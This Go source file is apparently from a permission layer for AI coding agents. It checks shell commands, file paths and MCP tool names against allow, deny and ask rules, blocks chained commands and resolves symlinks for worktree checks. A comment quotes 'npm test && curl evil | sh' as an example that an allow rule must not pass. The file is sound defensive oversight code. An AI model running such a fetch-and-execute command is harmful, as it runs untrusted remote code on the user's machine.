package attention

import (
	"encoding/json"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"

	"github.com/gethash/sulky/internal/acp"
	"github.com/gethash/sulky/internal/config"
)

// Policy actions.
const (
	ActionAllow = "allow"
	ActionDeny  = "deny"
	ActionAsk   = "ask"
)

// PolicyInput is what rules are matched against.
type PolicyInput struct {
	Kind string // ACP tool kind
	// Command is the shell command (execute) as the harness gave it
	// (acp.CommandOf's raw). Rules also see the script a shell wrapper
	// around it runs (acp.UnwrapShell): a deny or ask rule matches either,
	// an allow rule only the script.
	Command string
	Paths   []string // file paths / URLs
	// Tool is the harness's name of the tool (acp.ToolCallInfo.ToolName;
	// for Codex, which names none, and Antigravity, which names every MCP
	// tool call_mcp_tool, server and tool of its tool call in
	// config.MCPToolNeutral);
	// ToolForm how that harness names an MCP tool
	// (config.Harness.MCPToolName), set by whoever knows the harness. A
	// rule's tool matches when the form turns it into Tool. Where sulky
	// named the tool itself (Codex, Antigravity, OpenCode's Code Mode),
	// PolicyInputFrom sets ToolForm to config.MCPToolNeutral.
	Tool     string
	ToolForm string
}

// PolicyInputFrom extracts the match input from a permission request's tool call.
func PolicyInputFrom(tc acp.ToolCallInfo) PolicyInput {
	in := PolicyInput{Kind: tc.Kind, Tool: tc.ToolName()}
	if server, tool, _, ok := tc.MCPTool(); ok {
		in.Tool, in.ToolForm = config.MCPToolNameOf(config.MCPToolNeutral, server, tool), config.MCPToolNeutral
	}
	if tools, ok := CodeModeTools(tc); ok && len(tools) == 1 {
		// One MCP tool in OpenCode's Code Mode: a rule for it decides.
		// Several, or one reached another way, leave the wrapper's name,
		// which no tool rule matches: the person decides.
		in.Tool, in.ToolForm = config.MCPToolName(config.MCPToolNeutral, tools[0]), config.MCPToolNeutral
	}
	in.Command, _ = acp.CommandOf(tc.RawInput)
	var raw map[string]any
	if json.Unmarshal(tc.RawInput, &raw) == nil {
		// Antigravity's keys start upper case (CommandLine, Path).
		for _, k := range []string{"file_path", "path", "notebook_path", "url", "Path"} {
			if v, ok := raw[k].(string); ok && v != "" {
				in.Paths = append(in.Paths, v)
			}
		}
	}
	var locs []struct {
		Path string `json:"path"`
	}
	if json.Unmarshal(tc.Locations, &locs) == nil {
		for _, l := range locs {
			if l.Path != "" && !slices.ContainsFunc(in.Paths, func(x string) bool { return strings.EqualFold(x, l.Path) }) {
				in.Paths = append(in.Paths, l.Path)
			}
		}
	}
	return in
}

// PolicyDecision is the result of evaluating rules.
type PolicyDecision struct {
	Action string // allow | deny | ask
	Rule   int    // index of the matching rule, -1 if none
	Reason string
	// Stop names the stop whose rule decided ("edits", "auto") when no
	// policy rule did.
	Stop string
}

// StopContext is what a session's stop adds to the rules: the stop it is
// in and the directories that count as its worktree (the workspace and
// its repos). Base, if set, is where a relative path counts from for the
// stop's rule (policy.test, where a person types "src/app.go"); without
// it a relative path never counts as inside.
type StopContext struct {
	Stop  string
	Roots []string
	Base  string
}

var (
	reMu    sync.Mutex
	reCache = map[string]*regexp.Regexp{}
)

func compile(expr string) *regexp.Regexp {
	reMu.Lock()
	defer reMu.Unlock()
	if re, ok := reCache[expr]; ok {
		return re
	}
	re, err := regexp.Compile(expr)
	if err != nil {
		re = nil // validated at config load; treat as non-matching
	}
	reCache[expr] = re
	return re
}

// compoundRe detects shell operators that chain, background, substitute or
// redirect commands: ; & && | || ` $( < > and line breaks.
var compoundRe = regexp.MustCompile("[;&|`<>\\n\\r]|\\$\\(")

// IsCompound reports whether a shell command chains/redirects commands.
func IsCompound(cmd string) bool { return compoundRe.MatchString(cmd) }

// How a rule fared in Trace: the part of it that did not match, or that it
// matched (and so decided).
const (
	CheckKind    = "kind"    // made for another tool kind
	CheckCommand = "command" // its command pattern did not match
	CheckPath    = "path"    // its path pattern did not match (an allow: not every path)
	CheckChained = "chained" // an allow that does not cover chained or redirected commands
	CheckTool    = "tool"    // it names another MCP tool (or the harness names none)
	CheckMatch   = "match"   // it matched and decided
	// The stop's rule after the policies (TraceStop; Rule -1, Stop set):
	CheckOutside = "outside" // edits: not an edit inside the worktree
	CheckAsks    = "asks"    // the stop answers nothing itself (plan, ask; a plan to approve)
)

// RuleCheck is one rule as Trace went past it; with Stop set, the stop's
// rule after the policies (Rule -1).
type RuleCheck struct {
	Rule    int    `json:"rule"`
	Outcome string `json:"outcome"` // Check*
	Stop    string `json:"stop,omitempty"`
}

// Evaluate applies rules in order; the first match wins, default is ask.
// An allow rule that is blocked because the command is compound does not end
// the evaluation: a later deny rule (e.g. "rm -rf") must still win.
func Evaluate(rules []config.Policy, in PolicyInput) PolicyDecision {
	return evaluate(rules, in, nil)
}

// Trace is Evaluate that also says how each rule up to the deciding one
// fared (all of them when none decides): what policy.test shows.
func Trace(rules []config.Policy, in PolicyInput) (PolicyDecision, []RuleCheck) {
	var trace []RuleCheck
	d := evaluate(rules, in, &trace)
	return d, trace
}

// EvaluateStop is Evaluate in a session's stop. Policy rules decide
// first, in every stop; a request no rule decides is then answered by the
// stop: in edits an edit whose every path lies inside the worktree
// (symlinks resolved on both sides) is allowed, in auto everything is
// allowed; plan, ask and anything else ask. A switch_mode request (a plan
// to approve) always goes to the person. An allow is answered with
// allow_once, never allow_always.
func EvaluateStop(rules []config.Policy, in PolicyInput, sc StopContext) PolicyDecision {
	return stopDecide(evaluate(rules, in, nil), in, sc)
}

// TraceStop is Trace in a session's stop (see EvaluateStop). When no
// rule decided, the trace ends with the stop's own entry: match (it
// answered), outside or kind (edits: not an edit inside the worktree) or
// asks.
func TraceStop(rules []config.Policy, in PolicyInput, sc StopContext) (PolicyDecision, []RuleCheck) {
	var trace []RuleCheck
	d := evaluate(rules, in, &trace)
	sd := stopDecide(d, in, sc)
	if d.Action == ActionAsk && (d.Rule < 0 || d.Reason != "") && sc.Stop != "" {
		c := RuleCheck{Rule: -1, Stop: sc.Stop, Outcome: CheckAsks}
		switch {
		case sd.Stop != "":
			c.Outcome = CheckMatch
		case in.Kind == "switch_mode":
		case sc.Stop == config.StopEdits && in.Kind != "edit":
			c.Outcome = CheckKind
		case sc.Stop == config.StopEdits:
			c.Outcome = CheckOutside
		}
		trace = append(trace, c)
	}
	return sd, trace
}

// stopDecide lets the stop answer what no rule decided. An allow rule
// blocked by a chained command counts as no decision: in auto the deny
// rules after it have had their say.
func stopDecide(d PolicyDecision, in PolicyInput, sc StopContext) PolicyDecision {
	if d.Action != ActionAsk || (d.Rule >= 0 && d.Reason == "") || in.Kind == "switch_mode" {
		return d
	}
	switch sc.Stop {
	case config.StopAuto:
		return PolicyDecision{Action: ActionAllow, Rule: -1, Stop: config.StopAuto, Reason: "stop auto"}
	case config.StopEdits:
		if in.Kind == "edit" && InsideRoots(based(in.Paths, sc.Base), sc.Roots) {
			return PolicyDecision{Action: ActionAllow, Rule: -1, Stop: config.StopEdits, Reason: "stop edits"}
		}
	}
	return d
}

// based makes relative paths absolute from base ("" leaves them).
func based(paths []string, base string) []string {
	if base == "" {
		return paths
	}
	out := make([]string, len(paths))
	for i, p := range paths {
		if !filepath.IsAbs(p) {
			p = filepath.Join(base, p)
		}
		out[i] = p
	}
	return out
}

// InsideRoots reports whether every path is absolute and, with symlinks
// resolved, inside one of roots (also resolved). A path that does not
// exist yet (a new file) counts by its nearest existing parent.
func InsideRoots(paths, roots []string) bool {
	if len(paths) == 0 || len(roots) == 0 {
		return false
	}
	var rs []string
	for _, r := range roots {
		if r != "" {
			rs = append(rs, resolvePath(r))
		}
	}
	for _, p := range paths {
		if !filepath.IsAbs(p) {
			return false
		}
		rp := resolvePath(p)
		if !slices.ContainsFunc(rs, func(r string) bool { return rp == r || strings.HasPrefix(rp, r+string(filepath.Separator)) }) {
			return false
		}
	}
	return true
}

// resolvePath cleans p and resolves symlinks in its longest existing
// prefix.
func resolvePath(p string) string {
	p = filepath.Clean(p)
	rest := ""
	for cur := p; ; {
		if r, err := filepath.EvalSymlinks(cur); err == nil {
			return filepath.Join(r, rest)
		}
		parent := filepath.Dir(cur)
		if parent == cur {
			return p
		}
		rest = filepath.Join(filepath.Base(cur), rest)
		cur = parent
	}
}

func evaluate(rules []config.Policy, in PolicyInput, trace *[]RuleCheck) PolicyDecision {
	note := func(i int, outcome string) {
		if trace != nil {
			*trace = append(*trace, RuleCheck{Rule: i, Outcome: outcome})
		}
	}
	// Codex runs a command as `/bin/zsh -lc "<script>"` or an argv array:
	// an anchored deny rule must catch the script inside. An allow rule
	// sees only the script, so a wrapper cannot carry a chained script
	// past it.
	script := acp.UnwrapShell(in.Command)
	blocked := -1
	for i, r := range rules {
		if r.Kind != "" && r.Kind != "*" && r.Kind != in.Kind {
			note(i, CheckKind)
			continue
		}
		if r.Command != "" {
			re := compile(r.Command)
			matched := re != nil && in.Command != "" &&
				(re.MatchString(script) || r.Action != ActionAllow && re.MatchString(in.Command))
			if !matched {
				note(i, CheckCommand)
				continue
			}
		}
		if r.Tool != "" {
			if in.Tool == "" || config.MCPToolName(in.ToolForm, r.Tool) != in.Tool {
				note(i, CheckTool)
				continue
			}
		}
		if r.Path != "" {
			re := compile(r.Path)
			if re == nil || !pathsMatch(re, in.Paths, r.Action == ActionAllow) {
				note(i, CheckPath)
				continue
			}
		}
		// An allow rule never approves chained/redirected shell commands
		// unless explicitly permitted: "^npm test" must not allow
		// "npm test && curl evil | sh".
		if r.Action == ActionAllow && in.Command != "" && !r.AllowCompound && IsCompound(script) {
			if blocked < 0 {
				blocked = i
			}
			note(i, CheckChained)
			continue
		}
		note(i, CheckMatch)
		return PolicyDecision{Action: r.Action, Rule: i}
	}
	if blocked >= 0 {
		return PolicyDecision{Action: ActionAsk, Rule: blocked, Reason: "compound command – allow rule requires allow_compound"}
	}
	return PolicyDecision{Action: ActionAsk, Rule: -1}
}

// pathsMatch matches the cleaned paths ("/repo/../etc" is "/etc"). An allow
// rule must cover every path a tool touches; any other rule (deny, ask)
// applies as soon as one path matches.
func pathsMatch(re *regexp.Regexp, paths []string, all bool) bool {
	if len(paths) == 0 {
		return false
	}
	for _, p := range paths {
		if re.MatchString(filepath.Clean(p)) != all {
			return !all
		}
	}
	return all
}
